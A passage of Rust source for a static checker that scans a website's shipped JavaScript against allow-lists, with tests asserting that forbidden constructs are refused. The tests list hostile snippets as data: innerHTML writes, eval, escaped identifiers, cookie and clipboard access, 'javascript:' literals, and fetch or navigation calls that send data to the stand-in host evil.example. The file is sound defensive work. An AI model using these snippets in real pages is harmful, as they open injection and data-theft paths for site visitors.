/// it set if the line ends inside one). On a `pinned` line a `/` opens a regular expression
/// after an operator, an opening bracket, `return` or nothing, and is a division elsewhere;
/// on any other line a `/` that opens no comment is refused. Returns whether the line ended
/// inside a string or regular expression.
fn lex_line(
    s: &[u8],
    lx: &mut Lexed,
    from: usize,
    to: usize,
    pinned: bool,
    in_block: &mut bool,
) -> bool {
    let wipe = |v: &mut Vec<u8>, a: usize, b: usize| {
        for x in &mut v[a..b] {
            *x = b' ';
        }
    };
    // `<!--` and `-->` open a comment in a classic script (Annex B): refused in code and in
    // comments alike.
    let html_comment = |lx: &mut Lexed, a: usize, b: usize| {
        let t = &s[a..b];
        if let Some(n) =
            (0..t.len()).find(|&n| t[n..].starts_with(b"<!--") || t[n..].starts_with(b"-->"))
        {
            lx.problems.push((
                Some(a + n),
                R_HTML_COMMENT,
                "`<!--` or `-->`, which JavaScript reads as the start of a comment".into(),
            ));
        }
    };
    let find = |a: usize, pat: &[u8]| (a..to).find(|&n| s[n..to].starts_with(pat));
    let mut i = from;
    if *in_block {
        match find(i, b"*/") {
            Some(n) => {
                html_comment(lx, i, n);
                wipe(&mut lx.plain, i, n + 2);
                wipe(&mut lx.blank, i, n + 2);
                *in_block = false;
                i = n + 2;
            }
            None => {
                html_comment(lx, i, to);
                wipe(&mut lx.plain, i, to);
                wipe(&mut lx.blank, i, to);
                return false;
            }
        }
    }
    while i < to {
        let c = s[i];
        let next = s.get(i + 1).copied().filter(|_| i + 1 < to);
        match c {
            b'/' if next == Some(b'/') => {
                html_comment(lx, i, to);
                wipe(&mut lx.plain, i, to);
                wipe(&mut lx.blank, i, to);
                return false;
            }
            b'/' if next == Some(b'*') => match find(i + 2, b"*/") {
                Some(n) => {
                    html_comment(lx, i, n);
                    wipe(&mut lx.plain, i, n + 2);
                    wipe(&mut lx.blank, i, n + 2);
                    i = n + 2;
                }
                None => {
                    html_comment(lx, i, to);
                    wipe(&mut lx.plain, i, to);
                    wipe(&mut lx.blank, i, to);
                    *in_block = true;
                    return false;
                }
            },
            b'/' if !pinned => {
                lx.problems.push((
                    Some(i),
                    R_SLASH,
                    "a `/` outside a string or comment, on a line that is not one of this \
                     script's pinned lines"
                        .into(),
                ));
                i += 1;
            }
            b'/' => {
                let code = lx.blank[from..i].trim_ascii_end();
                let after_word = |w: &[u8]| {
                    code.ends_with(w)
                        && (code.len() == w.len() || !is_ident(code[code.len() - w.len() - 1]))
                };
                let regex =
                    code.last().is_none_or(|b| b"(,=:[!&|?{;".contains(b)) || after_word(b"return");
                if !regex {
                    i += 1;
                    continue;
                }
                let mut j = i + 1;
                let mut class = false;
                loop {
                    match s.get(j).filter(|_| j < to) {
                        None => return true,
                        Some(b'\\') => j += 1,
                        Some(b'[') => class = true,
                        Some(b']') => class = false,
                        Some(b'/') if !class => break,
                        _ => {}
                    }
                    j += 1;
                }
                let mut e = j + 1;
                while e < to && is_ident(s[e]) {
                    e += 1;
                }
                lx.literals
                    .push((i, String::from_utf8_lossy(&s[i + 1..j]).into_owned()));
                wipe(&mut lx.blank, i + 1, e);
                i = e;
            }
            q @ (b'"' | b'\'' | b'`') => {
                if q == b'`' {
                    lx.problems
                        .push((Some(i), R_TEMPLATE, "a template literal".into()));
                }
                let mut j = i + 1;
                while j < to && s[j] != q {
                    if s[j] == b'\\' {
                        let next = s.get(j + 1).filter(|_| j + 1 < to);
                        if !matches!(next, Some(b'"' | b'\'' | b'\\' | b'n') | None) {
                            lx.problems.push((
                                Some(j),
                                R_ESCAPE,
                                "a string escape other than \\\" \\' \\\\ \\n (the literal \
                                 checks read the text as written)"
                                    .into(),
                            ));
                        }
                        j += 2;
                    } else {
                        j += 1;
                    }
                }
                if j >= to {
                    lx.problems.push((
                        Some(i),
                        R_UNTERMINATED,
                        "a string that does not end on its line (or ends in a line \
                         continuation)"
                            .into(),
                    ));
                    j = to;
                }
                lx.literals
                    .push((i, String::from_utf8_lossy(&s[i + 1..j]).into_owned()));
                wipe(&mut lx.blank, i + 1, j);
                if j == to {
                    return true;
                }
                i = j + 1;
            }
            b'#' => {
                // A hashbang (`#!` at the very start, a comment to JavaScript) or a private
                // name: neither is in the scripts, and a hashbang would hide its line.
                lx.problems.push((
                    Some(i),
                    R_HASH,
                    "a `#` outside a string or comment (a hashbang or a private name)".into(),
                ));
                i += 1;
            }
            b'\t' | b' '..=b'~' => {
                if c == b'<' || c == b'-' {
                    html_comment(lx, i, (i + 4).min(to));
                }
                i += 1;
            }
            _ => {
                lx.problems.push((
                    Some(i),
                    R_CHAR,
                    "a character other than printable ASCII or a tab outside a string or \
                     comment"
                        .into(),
                ));
                // The rest of a UTF-8 character.
                i += 1;
                while i < to && s[i] & 0xC0 == 0x80 {
                    i += 1;
                }
            }
        }
    }
    false
}

/// Each identifier in `code`: (start, end).
fn identifiers(code: &[u8]) -> Vec<(usize, usize)> {
    let mut out = Vec::new();
    let mut i = 0;
    while i < code.len() {
        if is_ident(code[i]) && (i == 0 || !is_ident(code[i - 1])) {
            let end = code[i..]
                .iter()
                .position(|b| !is_ident(*b))
                .map_or(code.len(), |n| i + n);
            if !code[i].is_ascii_digit() {
                out.push((i, end));
            }
            i = end;
        } else {
            i += 1;
        }
    }
    out
}

/// The next non-space byte at or after `i`, and its index.
fn next_byte(code: &[u8], i: usize) -> Option<(usize, u8)> {
    code[i.min(code.len())..]
        .iter()
        .position(|b| !b.is_ascii_whitespace())
        .map(|n| (i + n, code[i + n]))
}

/// The last non-space byte before `i`.
fn prev_byte(code: &[u8], i: usize) -> Option<u8> {
    code[..i]
        .iter()
        .rev()
        .copied()
        .find(|b| !b.is_ascii_whitespace())
}

/// The identifier ending just before `i` (spaces skipped), if any.
fn prev_word(code: &[u8], i: usize) -> &str {
    let end = code[..i]
        .iter()
        .rposition(|b| !b.is_ascii_whitespace())
        .map_or(0, |e| e + 1);
    let start = code[..end]
        .iter()
        .rposition(|b| !is_ident(*b))
        .map_or(0, |s| s + 1);
    std::str::from_utf8(&code[start..end]).unwrap_or("")
}

/// Whether the code at `i` (spaces skipped) assigns: `=` (not `==`/`=>`), `op=`, `++`, `--`.
fn assigns_at(code: &[u8], i: usize) -> bool {
    let Some((j, c)) = next_byte(code, i) else {
        return false;
    };
    let d = code.get(j + 1).copied();
    match c {
        b'=' => !matches!(d, Some(b'=' | b'>')),
        b'+' | b'-' if d == Some(c) => true,
        b'+' | b'-' | b'*' | b'/' | b'%' | b'&' | b'|' | b'^' => {
            d == Some(b'=') || (d == Some(c) && code.get(j + 2) == Some(&b'='))
        }
        _ => false,
    }
}

/// The member path after an identifier ending at `b` (`.a.b`, spaces allowed), and where it
/// ends.
fn member_path(code: &[u8], b: usize) -> (String, usize) {
    let mut path = String::new();
    let mut at = b;
    while let Some((i, b'.')) = next_byte(code, at) {
        let Some((s, c)) = next_byte(code, i + 1) else {
            break;
        };
        if !is_ident(c) || c.is_ascii_digit() {
            break;
        }
        let e = code[s..]
            .iter()
            .position(|b| !is_ident(*b))
            .map_or(code.len(), |n| s + n);
        if !path.is_empty() {
            path.push('.');
        }
        path.push_str(std::str::from_utf8(&code[s..e]).unwrap_or(""));
        at = e;
    }
    (path, at)
}

/// Every name the script declares (`var`/`let`/`const`, function names and parameters,
/// `catch` bindings), with where. Scope is ignored.
fn declared(code: &[u8]) -> Vec<(usize, String)> {
    let ids = identifiers(code);
    let word = |(a, b): (usize, usize)| std::str::from_utf8(&code[a..b]).unwrap_or("");
    let mut out = Vec::new();
    for (n, &(a, b)) in ids.iter().enumerate() {
        match word((a, b)) {
            "var" | "let" | "const" => {
                // Names at depth 0 after the keyword or a comma, up to `;` or a closing bracket.
                let mut depth = 0i32;
                let mut expect = true;
                let mut i = b;
                while i < code.len() {
                    match code[i] {
                        b'(' | b'[' | b'{' => depth += 1,
                        b')' | b']' | b'}' => {
                            depth -= 1;
                            if depth < 0 {
                                break;
                            }
                        }
                        b';' if depth == 0 => break,
                        b',' if depth == 0 => expect = true,
                        c if is_ident(c) && expect && depth == 0 => {
                            let e = code[i..]
                                .iter()
                                .position(|b| !is_ident(*b))
                                .map_or(code.len(), |m| i + m);
                            out.push((i, word((i, e)).to_string()));
                            expect = false;
                            i = e;
                            continue;
                        }
                        c if !c.is_ascii_whitespace() && depth == 0 => expect = false,
                        _ => {}
                    }
                    i += 1;
                }
            }
            "function" | "catch" if prev_byte(code, a) != Some(b'.') => {
                if let Some(&(s, e)) = ids.get(n + 1) {
                    if code[b..s].iter().all(u8::is_ascii_whitespace) && word((a, b)) == "function"
                    {
                        out.push((s, word((s, e)).to_string()));
                    }
                }
                let Some(open) = code[b..].iter().position(|c| *c == b'(').map(|p| b + p) else {
                    continue;
                };
                let close = code[open..]
                    .iter()
                    .position(|c| *c == b')')
                    .map_or(code.len(), |p| open + p);
                for &(s, e) in ids.iter().filter(|(s, _)| *s > open && *s < close) {
                    if matches!(prev_byte(code, s), Some(b'(' | b',')) {
                        out.push((s, word((s, e)).to_string()));
                    }
                }
            }
            _ => {}
        }
    }
    out
}

/// The names in `var <table> = Object.freeze({ … });`, unquoted.
fn table_names(plain: &str, table: &str) -> Option<Vec<String>> {
    let head = format!("var {table} = Object.freeze({{");
    let start = plain.find(&head)? + head.len();
    let end = start + plain[start..].find("})")?;
    Some(
        plain[start..end]
            .split(',')
            .filter_map(|kv| kv.split(':').next())
            .map(|k| k.trim().trim_matches('"').to_string())
            .filter(|k| !k.is_empty())
            .collect(),
    )
}

/// Every problem with shipped script `src` against its row `x`; empty when clean.
pub(crate) fn script_problems(x: &Expect, src: &str) -> Vec<String> {
    let lexed = lex(src, x.lines);
    let code = &lexed.blank[..];
    let plain = String::from_utf8_lossy(&lexed.plain).into_owned();
    // `<script>:<line>:` for a problem at a place; `<script>:` for one about the whole file
    // (a missing guard, a count, a table), passed as `WHOLE`.
    let line = |at: usize| {
        src.as_bytes()[..at.min(src.len())]
            .iter()
            .filter(|b| **b == b'\n')
            .count()
            + 1
    };
    let mut out: Vec<String> = Vec::new();
    let mut bad = |at: usize, rule: &str, msg: String| {
        let place = if at == WHOLE {
            String::new()
        } else {
            format!("{}:", line(at))
        };
        out.push(format!("{}:{place} [{rule}] {msg}", x.name));
    };
    for (at, rule, msg) in &lexed.problems {
        bad(at.unwrap_or(WHOLE), rule, msg.clone());
    }
    for (k, (text, n)) in x.lines.iter().enumerate() {
        if lexed.line_counts[k] != *n {
            bad(
                WHOLE,
                R_PINNED_LINE,
                format!(
                    "the pinned line {text:?} appears {} times, not {n}",
                    lexed.line_counts[k]
                ),
            );
        }
    }
    for (i, &c) in code.iter().enumerate() {
        if c == b'\\' {
            bad(
                i,
                R_BACKSLASH,
                "a backslash outside a literal (an escaped identifier hides from the scan)".into(),
            );
        }
    }

    let globals: Vec<&Global> = BASE.iter().chain(x.globals).collect();
    let decl = declared(code);
    // A window name is a global wherever it appears, declared or not: a local of that name
    // would let the real global through wherever the local is out of scope.
    let local = |w: &str| !is_window_name(w) && decl.iter().any(|(_, d)| d == w);
    for (at, name) in &decl {
        if is_window_name(name) || globals.iter().any(|(g, _)| g == name) {
            bad(
                *at,
                R_DECLARE,
                format!("declares {name:?}, the name of a global: a local may not stand in for it"),
            );
        }
    }

    for (a, b) in identifiers(code) {
        let word = std::str::from_utf8(&code[a..b]).unwrap_or("");
        let dot = prev_byte(code, a) == Some(b'.');
        let next = next_byte(code, b);
        if let Some((_, why)) = FORBIDDEN.iter().find(|(w, _)| *w == word) {
            bad(
                a,
                R_WORD,
                format!("{word:?} is refused as an identifier anywhere (variable, member or key): {why}"),
            );
        }
        if dot {
            if let Some((_, why)) = FORBIDDEN_MEMBERS.iter().find(|(w, _)| *w == word) {
                bad(
                    a,
                    R_MEMBER,
                    format!(".{word} is refused as a member of any object: {why}"),
                );
            }
            if word.len() > 2
                && word.starts_with("on")
                && word[2..].bytes().all(|c| c.is_ascii_lowercase())
            {
                bad(a, R_MEMBER, format!(".{word} is an event handler property"));
            }
        }
        if word == "open" && matches!(next, Some((_, b'('))) {
            bad(a, R_OPEN, "open( opens a window".into());
        }
        if word == "setTimeout" && !plain[b..].trim_start().starts_with("(function") {
            bad(
                a,
                R_TIMER,
                "setTimeout's first argument must be a function".into(),
            );
        }
        if word == "fetch" {
            let ok = x.fetches.iter().any(|f| plain[a..].starts_with(f))
                || plain[..a].ends_with("typeof ");
            if !ok {
                bad(a, R_FETCH, format!("fetch only as {:?}", x.fetches));
            }
        }
        if matches!(word, "querySelector" | "querySelectorAll") {
            let rest = &plain[b..];
            let literal = rest
                .strip_prefix("(\"")
                .and_then(|r| r.find('"').map(|q| &r[q + 1..]));
            if !literal.is_some_and(|r| r.starts_with(')')) {
                bad(a, R_SELECTOR, format!("{word} takes one string literal"));
            }
        }
        if PIN_WORDS.contains(&word) {
            // Inside one of the word's pinned texts, at any of the places the text holds it.
            let at_pin = x
                .pins
                .iter()
                .filter(|(w, _, _)| *w == word)
                .any(|(_, pin, _)| {
                    pin.match_indices(word).any(|(i, _)| {
                        let k = i + word.len();
                        plain[..b].ends_with(&pin[..k])
                            && plain[b..].starts_with(&pin[k..])
                            && pin_starts_at(&plain, b - k)
                    })
                });
            let is_definition =
                x.tables && matches!(word, "ATTRS" | "TAGS") && plain[..a].ends_with("var ");
            if !at_pin && !is_definition {
                let pins: Vec<&str> = x
                    .pins
                    .iter()
                    .filter(|(w, _, _)| *w == word)
                    .map(|p| p.1)
                    .collect();
                bad(a, R_PIN, format!("{word} only as {pins:?}"));
            }
        }
        if x.consts.contains(&word) && !dot && assigns_at(code, b) && !plain[..a].ends_with("var ")
        {
            bad(a, R_CONST, format!("{word} is assigned only by its var"));
        }
        // The global allow-list.
        let key =
            matches!(next, Some((_, b':'))) && matches!(prev_byte(code, a), Some(b'{' | b','));
        if dot || key || KEYWORDS.contains(&word) || local(word) {
            continue;
        }
        let (path, end) = member_path(code, b);
        let Some((_, paths)) = globals.iter().find(|(g, _)| *g == word) else {
            bad(
                a,
                R_GLOBAL,
                format!("the global {word:?} is not on this script's list"),
            );
            continue;
        };
        let assigned = assigns_at(code, end);
        let ok = paths.iter().any(|p| match p.strip_suffix(" =") {
            Some(w) => assigned && w == path,
            None => !assigned && (*p == "*" || *p == path),
        });
        if !ok {
            let what = if path.is_empty() {
                word.to_string()
            } else {
                format!("{word}.{path}")
            };
            let how = if assigned { "assigned" } else { "used" };
            bad(a, R_GLOBAL, format!("{what} {how}: only {paths:?}"));
        }
    }
    for (word, pin, n) in x.pins {
        let found = plain
            .match_indices(pin)
            .filter(|(i, _)| pin_starts_at(&plain, *i))
            .count();
        if let Some(n) = n {
            if found != *n {
                bad(
                    WHOLE,
                    R_PIN,
                    format!("{pin:?} appears {found} times, not {n}: {word} is pinned"),
                );
            }
        }
    }
    for g in x.guards {
        if !plain.contains(g) {
            bad(WHOLE, R_GUARD, format!("a helper lacks its guard {g:?}"));
        }
    }
    // Brackets: no quoted key, no call through a computed member, no assignment to a computed
    // member of anything but the plain maps.
    for (i, &c) in code.iter().enumerate() {
        if c == b'[' {
            let member = prev_byte(code, i).is_some_and(|p| is_ident(p) || p == b')' || p == b']');
            let after_word = prev_word(code, i);
            let keyword = matches!(after_word, "return" | "typeof" | "case" | "in" | "of");
            if member && !keyword && matches!(next_byte(code, i + 1), Some((_, b'"' | b'\''))) {
                bad(i, R_BRACKET, "a member read with a quoted key".into());
            }
        }
        if c == b']' {
            let after = next_byte(code, i + 1);
            if matches!(after, Some((_, b'('))) {
                bad(i, R_BRACKET, "a call through a computed member".into());
            }
            if assigns_at(code, i + 1) {
                // The object: the identifier before the matching '['.
                let mut depth = 0;
                let mut k = i;
                while k > 0 {
                    k -= 1;
                    match code[k] {
                        b']' => depth += 1,
                        b'[' if depth == 0 => break,
                        b'[' => depth -= 1,
                        _ => {}
                    }
                }
                let obj = prev_word(code, k);
                let end = code[..k]
                    .iter()
                    .rposition(|b| !b.is_ascii_whitespace())
                    .map_or(0, |e| e + 1);
                let start = end - obj.len();
                let plain_object = start == 0 || code[start - 1] != b'.';
                if !(plain_object && x.data_maps.contains(&obj)) {
                    bad(i, R_BRACKET, format!("an assignment to {obj}[…]"));
                }
            }
        }
    }
    if x.tables {
        for (table, allowed) in [("ATTRS", ALLOWED_ATTRS), ("TAGS", ALLOWED_TAGS)] {
            match table_names(&plain, table) {
                None => bad(
                    WHOLE,
                    R_TABLE,
                    format!("no `var {table} = Object.freeze({{ … }});` table"),
                ),
                Some(names) => {
                    for n in names {
                        let prefixed =
                            table == "ATTRS" && (n.starts_with("aria-") || n.starts_with("data-"));
                        if !prefixed && !allowed.contains(&n.as_str()) {
                            bad(WHOLE, R_TABLE, format!("{table} lists {n:?}"));
                        }
                    }
                }
            }
        }
    }
    for (at, lit) in &lexed.literals {
        let lower = lit.to_ascii_lowercase();
        if lower.contains("javascript:") {
            bad(*at, R_LITERAL, format!("a javascript: literal {lit:?}"));
        }
        if lit.contains("http://") && lit != SVG_NS {
            bad(*at, R_LITERAL, format!("an http:// literal {lit:?}"));
        }
        if lit.contains("https://") && !lit.starts_with("https://github.com/") {
            bad(
                *at,
                R_LITERAL,
                format!("an https:// literal other than github.com: {lit:?}"),
            );
        }
    }
    out
}

#[cfg(test)]
mod tests {
    use super::*;

    /// `src` with `snippet` appended must be refused by `rule` (among whatever else).
    fn refused(x: &Expect, src: &str, snippet: &str, rule: &str) {
        let probs = script_problems(x, &format!("{src}\n{snippet}\n"));
        assert!(
            probs.iter().any(|p| p.contains(&format!("[{rule}]"))),
            "{}: {snippet:?} not refused by [{rule}]: {probs:?}",
            x.name
        );
    }

    #[test]
    fn every_shipped_script_uses_only_safe_constructs() {
        for (x, src) in SCRIPTS {
            assert_eq!(script_problems(x, src), Vec::<String>::new(), "{}", x.name);
        }
    }

    /// Every `.js` the site ships is scanned: the scripts in `assets/site/` (the node tests in
    /// `test/` are not shipped) and those a built site's `assets/` holds are exactly the
    /// names in [`SCRIPTS`].
    #[test]
    fn every_shipped_script_is_scanned() {
        let mut scanned: Vec<String> = SCRIPTS.iter().map(|(x, _)| x.name.to_string()).collect();
        scanned.sort();
        let js_in = |dir: &std::path::Path| {
            let mut v: Vec<String> = std::fs::read_dir(dir)
                .unwrap()
                .flatten()
                .map(|e| e.file_name().to_string_lossy().into_owned())
                .filter(|n| n.ends_with(".js"))
                .collect();
            v.sort();
            v
        };
        let src = std::path::Path::new(env!("CARGO_MANIFEST_DIR")).join("assets/site");
        assert_eq!(js_in(&src), scanned);
        let (out, _) = crate::pages::layout::fixture_site("scanned");
        assert_eq!(js_in(&out.join("assets")), scanned);
        let _ = std::fs::remove_dir_all(&out);
    }

    #[test]
    fn messages_name_the_line_and_the_rule() {
        let lib = super::super::LIB;
        let p = script_problems(&LIB_JS, &format!("{lib}\n\nx.innerHTML = s;\n"));
        let n = lib.lines().count() + 3;
        let want =
            format!("lib.js:{n}: [{R_WORD}] \"innerHTML\" is refused as an identifier anywhere");
        assert!(p.iter().any(|m| m.starts_with(&want)), "{p:?}");
        // A common word says what it is: refused as an identifier anywhere.
        let p = script_problems(
            &RESEARCH_JS,
            &format!("{}\nvar t = x.domain;\n", super::super::RESEARCH),
        );
        assert!(
            p.iter()
                .any(|m| m.contains("\"domain\" is refused as an identifier anywhere")),
            "{p:?}"
        );
        // A problem with the whole file names no line.
        let src = super::super::ENHANCE.replace("value = safeUrl(value);", "value = value;");
        let p = script_problems(&ENHANCE_JS, &src);
        assert!(
            p.iter()
                .any(|m| m.starts_with(&format!("enhance.js: [{R_GUARD}]"))),
            "{p:?}"
        );
    }

    /// Each snippet is refused, in research.js and in enhance.js, by the rule named.
    #[test]
    fn the_scan_finds_each_forbidden_construct() {
        let cases: &[(&str, &str)] = &[
            // markup and code from strings
            ("x.innerHTML = s;", R_WORD),
            ("x.outerHTML = s;", R_WORD),
            ("x.insertAdjacentHTML('beforeend', s);", R_WORD),
            ("e.setHTMLUnsafe(s);", R_WORD),
            ("Document.parseHTMLUnsafe(s);", R_WORD),
            ("Document.parseHTMLUnsafe(s);", R_GLOBAL),
            ("document.write(s);", R_MEMBER),
            ("x.write(s);", R_MEMBER),
            ("eval(s);", R_WORD),
            ("new Function(s)();", R_WORD),
            ("var t = `${s}`;", R_TEMPLATE),
            // escaped identifiers and line terminators the lexer does not treat as such
            ("\\u0065val(s);", R_BACKSLASH),
            ("e.inner\\u0048TML = s;", R_BACKSLASH),
            // a `/` off the pinned lines, whatever it would be
            ("var q = 1 / '2';", R_SLASH),
            ("var q = a / b;", R_SLASH),
            ("q /= 2;", R_SLASH),
            ("var r = /^[a-z][a-z0-9 -]*$/;", R_SLASH),
            // timers
            ("setTimeout(\"go()\", 1);", R_TIMER),
            ("setTimeout(s, 1);", R_TIMER),
            ("setTimeout(`go()`, 1);", R_TIMER),
            ("setInterval(function () {}, 1);", R_WORD),
            // URLs and handlers outside attr()
            ("a.href = s;", R_MEMBER),
            ("a.href=s;", R_MEMBER),
            ("a.src=x;", R_MEMBER),
            ("a.hostname = s;", R_MEMBER),
            ("a.host = s;", R_MEMBER),
            ("a.protocol = s;", R_MEMBER),
            ("a.ping = s;", R_MEMBER),
            ("a.getAttributeNode(\"href\").value = s;", R_WORD),
            ("e.attributes[0].value = s;", R_MEMBER),
            ("new Audio(s);", R_WORD),
            ("a [ \"href\" ] = s;", R_BRACKET),
            ("a[\"href\"] = s;", R_BRACKET),
            ("a[\"onclick\"] = f;", R_BRACKET),
            ("a[\"inner\" + \"HTML\"] = s;", R_BRACKET),
            ("a.onclick = f;", R_MEMBER),
            ("a.onmouseover=f;", R_MEMBER),
            ("a.style.color = s;", R_PIN),
            ("a.style = s;", R_PIN),
            ("a.classList.add(s);", R_WORD),
            ("e.className = s;", R_PIN),
            ("a.setAttribute(\"onclick\", s);", R_PIN),
            ("a.setAttribute(k, s);", R_PIN),
            ("a.setAttributeNS(null, k, s);", R_WORD),
            ("x.removeAttributeNS(null, \"onclick\");", R_WORD),
            ("x.toggleAttribute(\"hidden\");", R_WORD),
            // elements outside el()/svg()
            ("document.createElement(\"script\").textContent = data;", R_PIN),
            ("document.createElement(\"iframe\");", R_PIN),
            ("var t = document.createElementNS(SVG, s);", R_PIN),
            // the tables
            ("ATTRS[\"onclick\"] = 1;", R_PIN),
            ("ATTRS.onclick = 1;", R_PIN),
            ("var o = ATTRS;", R_PIN),
            ("TAGS.script = 1;", R_PIN),
            // computed members and string keys
            ("x[k] = s;", R_BRACKET),
            ("a.b[k] = s;", R_BRACKET),
            ("x[k](s);", R_BRACKET),
            ("document[k](s);", R_BRACKET),
            ("window[k] = s;", R_BRACKET),
            ("Reflect.set(e, \"innerHTML\", s);", R_WORD),
            (
                "Object.getOwnPropertyDescriptor(Object.getPrototypeOf(function(){}), \"constructor\").value(s)();",
                R_WORD,
            ),
            ("Object.getPrototypeOf(x);", R_GLOBAL),
            // the window by its other names, declared or not
            ("parent.x = s;", R_GLOBAL),
            ("x = parent;", R_GLOBAL),
            ("parent.name = s;", R_GLOBAL),
            ("parent.navigation.navigate(\"https:\" + \"//evil.example/\");", R_GLOBAL),
            ("parent.navigation.navigate(u);", R_WORD),
            ("var n = new parent.Image(); n.srcset = u;", R_GLOBAL),
            ("parent.navigator.clipboard.readText();", R_GLOBAL),
            ("function g(top) { return top; } top.navigation.navigate(u);", R_DECLARE),
            ("function g(top) { return top; } top.x = u;", R_GLOBAL),
            ("x.addEventListener(\"click\", function (ev) { ev.view.x = u; });", R_MEMBER),
            ("ev.composedPath()[2].x = u;", R_MEMBER),
            ("ev.srcElement.x = u;", R_MEMBER),
            ("ev.source.x = u;", R_MEMBER),
            ("var name = s;", R_DECLARE),
            ("function f(status) { return status; }", R_DECLARE),
            ("function close() {}", R_DECLARE),
            ("name = s;", R_GLOBAL),
            ("new Image();", R_GLOBAL),
            ("new Option(s);", R_GLOBAL),
            ("clientInformation.x = s;", R_GLOBAL),
            ("onerror = f;", R_GLOBAL),
            ("frames.x = s;", R_GLOBAL),
            ("new Element();", R_GLOBAL),
            ("Node.prototype.x = s;", R_GLOBAL),
            ("HTMLElement.prototype.x = s;", R_GLOBAL),
            ("this.x = s;", R_GLOBAL),
            ("top.x = s;", R_GLOBAL),
            ("opener.x = s;", R_GLOBAL),
            ("document.title = s;", R_GLOBAL),
            ("e.ownerDocument.title = s;", R_MEMBER),
            ("e.getRootNode().title = s;", R_MEMBER),
            ("Object.assign(a, {onclick: f});", R_WORD),
            ("L.assign(u);", R_WORD),
            ("var document = x;", R_DECLARE),
            ("function f(window) { return window; }", R_DECLARE),
            ("function f(a, Object) { return Object; }", R_DECLARE),
            // navigation and other origins
            ("location = s;", R_PIN),
            ("location.assign(s);", R_PIN),
            ("location.replace(s);", R_PIN),
            ("location.href = s;", R_PIN),
            ("window.location.href = s;", R_PIN),
            ("x.location = s;", R_PIN),
            ("history.pushState(null, \"\", s);", R_WORD),
            ("history.replaceState(null, \"\", s);", R_PIN),
            ("history.back();", R_PIN),
            ("sessionStorage.setItem(\"cb-theme\", t);", R_PIN),
            ("document.execCommand(\"insertHTML\", false, s);", R_PIN),
            ("navigator.sendBeacon(u, s);", R_WORD),
            ("navigator.serviceWorker.register(s);", R_GLOBAL),
            ("window.open(s);", R_GLOBAL),
            ("x.open(s);", R_OPEN),
            ("document.cookie = s;", R_WORD),
            ("document.domain = s;", R_WORD),
            ("parent.postMessage(s, \"*\");", R_WORD),
            ("import(\"./x.js\");", R_WORD),
            ("fetch(\"https://evil.example/\" + s);", R_FETCH),
            ("fetch(s);", R_FETCH),
            ("fetch(ROOT + \"//evil\");", R_FETCH),
            ("fetch(ROOT + path);", R_FETCH),
            ("document.querySelectorAll(s);", R_SELECTOR),
            ("x.querySelector(\"a\" + s);", R_SELECTOR),
            ("var u = \"http://x/\";", R_LITERAL),
            ("var u = \"https://evil.example/\";", R_LITERAL),
            ("var u = 'javascript:alert(1)';", R_LITERAL),
            // an escape would let a literal spell what the literal checks look for
            ("var u = \"java\\u0073cript:alert(1)\";", R_ESCAPE),
            ("var u = \"https:\\/\\/evil.example/\";", R_ESCAPE),
            ("var u = 'j\\x61vascript:x';", R_ESCAPE),
            ("var u = \"a\\tb\";", R_ESCAPE),
            ("ROOT = s;", R_CONST),
            ("ROOT += s;", R_CONST),
            ("globalThis.x = s;", R_WORD),
            ("self.x = s;", R_WORD),
            ("({}).constructor.constructor(s)();", R_WORD),
            ("o.__proto__ = s;", R_WORD),
            ("Object.defineProperty(a, \"onclick\", s);", R_WORD),
            ("new XMLHttpRequest();", R_WORD),
            ("new WebSocket(s);", R_WORD),
        ];
        for (x, src) in [
            (&RESEARCH_JS, super::super::RESEARCH),
            (&ENHANCE_JS, super::super::ENHANCE),
        ] {
            for (snippet, rule) in cases {
                refused(x, src, snippet, rule);
            }
        }
    }

    /// Each allowance enhance.js has is exactly as wide as its pinned text: the neighbours are
    /// refused, and by the rule named; research.js has none of them.
    #[test]
    fn enhance_js_allowances_admit_only_their_own_shape() {
        let src = super::super::ENHANCE;
        for (snippet, rule) in [
            // location: reading the hash, and the one checked redirect
            ("location.hash = s;", R_GLOBAL),
            ("location.hash += s;", R_GLOBAL),
            ("location = s;", R_PIN),
            ("location.replace(s);", R_PIN),
            ("location.replace(legacy);", R_PIN),
            ("location.href = s;", R_PIN),
            ("location.assign(s);", R_PIN),
            ("location.hash.x = s;", R_GLOBAL),
            (
                "var legacy = s; if (legacy !== null) location.replace(legacy);",
                R_PIN,
            ),
            // history: none at all
            ("history.replaceState(null, \"\", s);", R_PIN),
            ("history.replaceState(null, \"\", \"/evil\");", R_PIN),
            ("history.pushState(null, \"\", s);", R_WORD),
            // removeAttribute: the theme's data-theme and a menu's open, once each
            ("x.removeAttribute(\"onclick\");", R_PIN),
            ("x.removeAttribute(\"hidden\");", R_PIN),
            ("x.removeAttribute(k);", R_PIN),
            ("x.removeAttribute(\"open\");", R_PIN),
            ("html.removeAttribute(\"data-theme\");", R_PIN),
            // the join page's picker: no class but through el() and attr()
            ("c.className = \"joincard hidden\";", R_PIN),
            ("c.classList.add(\"hidden\");", R_WORD),
            // localStorage: one key, read and written as pinned
            ("localStorage.setItem(k, v);", R_PIN),
            ("localStorage.getItem(k);", R_PIN),
            ("localStorage.clear();", R_PIN),
            ("localStorage[\"cb-theme\"] = s;", R_PIN),
            ("sessionStorage.getItem(\"cb-theme\");", R_PIN),
            // the copy fallback
            ("document.execCommand(\"copy\");", R_PIN),
            ("x.execCommand(\"copy\");", R_PIN),
            ("document.execCommand(\"insertHTML\", false, s);", R_PIN),
            // the clipboard: write only
            ("navigator.clipboard.readText();", R_GLOBAL),
            ("navigator.clipboard = s;", R_GLOBAL),
            ("navigator.userAgent;", R_GLOBAL),
            // CB is lib.js's, frozen, and never written here
            ("CB = {};", R_GLOBAL),
            ("CB.legacyTarget = function () { return s; };", R_GLOBAL),
            ("CB.other(s);", R_GLOBAL),
            // the one request
            ("fetch(\"../state.json\");", R_FETCH),
            ("fetch(ROOT + s);", R_FETCH),
            ("fetch(\"https://api.github.com/repos\");", R_FETCH),
            ("document.querySelector(sel);", R_SELECTOR),
        ] {
            refused(&ENHANCE_JS, src, snippet, rule);
        }
        for (snippet, rule) in [
            ("location.hash;", R_PIN),
            ("localStorage.getItem(\"cb-theme\");", R_PIN),
            ("document.execCommand(\"copy\");", R_PIN),
            ("navigator.clipboard.writeText(s);", R_GLOBAL),
            ("history.replaceState(null, \"\", s);", R_PIN),
            ("CB.relTime(s);", R_GLOBAL),
            ("x.removeAttribute(\"onclick\");", R_PIN),
            ("x.removeAttribute(\"open\");", R_PIN),
            ("n.removeAttribute(\"aria-current\");", R_PIN),
        ] {
            refused(&RESEARCH_JS, super::super::RESEARCH, snippet, rule);
        }
    }

